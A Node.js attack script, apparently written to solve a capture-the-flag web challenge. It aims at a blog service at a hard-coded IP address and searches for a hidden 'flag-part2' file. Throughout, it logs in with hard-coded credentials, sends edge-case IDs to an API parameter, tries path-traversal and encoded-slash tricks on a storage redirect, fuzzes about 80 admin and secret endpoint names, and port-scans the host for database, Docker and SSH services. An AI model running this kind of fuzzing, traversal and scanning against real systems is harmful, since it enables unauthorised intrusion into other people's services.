import net from 'node:net';
import { req, login } from './cli.mjs';

const B = 'blog-assets-1250000000';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 40)])[1];
const sidOf = r => (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];

async function rq(path, opt) {
  for (let i = 0; i < 3; i++) {
    try { return await req(path, opt); } catch { await new Promise(r => setTimeout(r, 120)); }
  }
  return { status: 0, text: '(netfail)', headers: {} };
}

console.log('=== A. page_id edge ids via authenticated session ===');
const s = await login('u6677', 'Passw0rd!');
const sid = s.sid || sidOf(s);
console.log(' sid', sid);
for (const id of ['0', '00', '0000', '1', '2026', '2027', '99999999999999999999']) {
  const b = Buffer.from(id).toString('base64');
  const r = await rq('/api/posts?page_id=' + encodeURIComponent(b), { sid });
  console.log(` ${String(r.status).padEnd(4)} id=${id.padEnd(22)} ${r.text.replace(/\s+/g, ' ').slice(0, 90)}`);
}

console.log('\n=== B. /cos redirect behaviour (manual, no follow) ===');
for (const p of [`/cos/${B}/.//flag-part2.txt`, `/cos/${B}/./flag-part2.txt`, `/cos/${B}/a/../flag-part2.txt`,
                 `/cos//${B}/flag-part2.txt`, `/cos/${B}%2Fflag-part2.txt`, `/cos/${B}/flag-part2.txt/`,
                 `/cos/${B}/%2e%2e/${B}/flag-part2.txt`]) {
  try {
    const r = await fetch('http://110.42.47.164:32073' + p, { redirect: 'manual' });
    const loc = r.headers.get('location') || '';
    console.log(` ${String(r.status).padEnd(4)} ${p.padEnd(52)} loc=${loc}`);
  } catch (e) { console.log(' ERR', p, e.message); }
}

console.log('\n=== C. authenticated path fuzz (GET + POST) ===');
const words = ['admin', 'posts', 'post', 'me', 'user', 'users', 'flag', 'flags', 'config', 'settings',
  'debug', 'export', 'backup', 'upload', 'files', 'file', 'cos', 'storage', 'bucket', 'objects', 'object',
  'session', 'sessions', 'token', 'tokens', 'role', 'roles', 'promote', 'grant', 'sudo', 'auth', 'login',
  'logout', 'register', 'signup', 'profile', 'account', 'accounts', 'whoami', 'list', 'all', 'search',
  'query', 'sql', 'exec', 'run', 'shell', 'env', 'health', 'healthz', 'status', 'version', 'metrics',
  'pprof', 'stats', 'logs', 'note', 'notes', 'part2', 'part', 'p2', 'getflag', 'flag2', 'secret', 'secrets',
  'key', 'keys', 'internal', 'private', 'manage', 'dashboard', 'panel', 'console', 'root', 'super'];
const prefixes = ['/api/', '/api/admin/', '/api/v1/', '/admin/', '/'];
let hits = [];
for (const pre of prefixes) {
  for (const w of words) {
    const p = pre + w;
    const g = await rq(p, { sid });
    if (g.status !== 404) hits.push([p, 'GET', g.status, g.text.slice(0, 80)]);
    const po = await rq(p, { sid, method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{}' });
    if (po.status !== 404) hits.push([p, 'POST', po.status, po.text.slice(0, 80)]);
  }
}
console.log(' hits:', hits.length);
for (const h of hits) console.log('  ', h[1], String(h[2]).padEnd(4), h[0].padEnd(28), h[3].replace(/\s+/g, ' '));

console.log('\n=== D. port scan 110.42.47.164 (selected) ===');
const ports = [];
for (let p = 32040; p <= 32100; p++) ports.push(p);
for (const p of [80, 443, 8080, 8081, 8888, 3000, 5000, 8000, 9000, 6379, 3306, 22, 21, 2375, 9090]) ports.push(p);
function probe(port, host) {
  return new Promise(res => {
    const sock = new net.Socket(); let done = false;
    const fin = v => { if (!done) { done = true; sock.destroy(); res(v); } };
    sock.setTimeout(1200);
    sock.once('connect', () => fin(true));
    sock.once('timeout', () => fin(false));
    sock.once('error', () => fin(false));
    sock.connect(port, host);
  });
}
const open = [];
const Q = 40;
let i = 0;
await Promise.all(Array.from({ length: Q }, async () => {
  while (i < ports.length) { const p = ports[i++]; if (await probe(p, '110.42.47.164')) open.push(p); }
}));
console.log(' open ports:', open.sort((a, b) => a - b).join(', ') || '(none)');
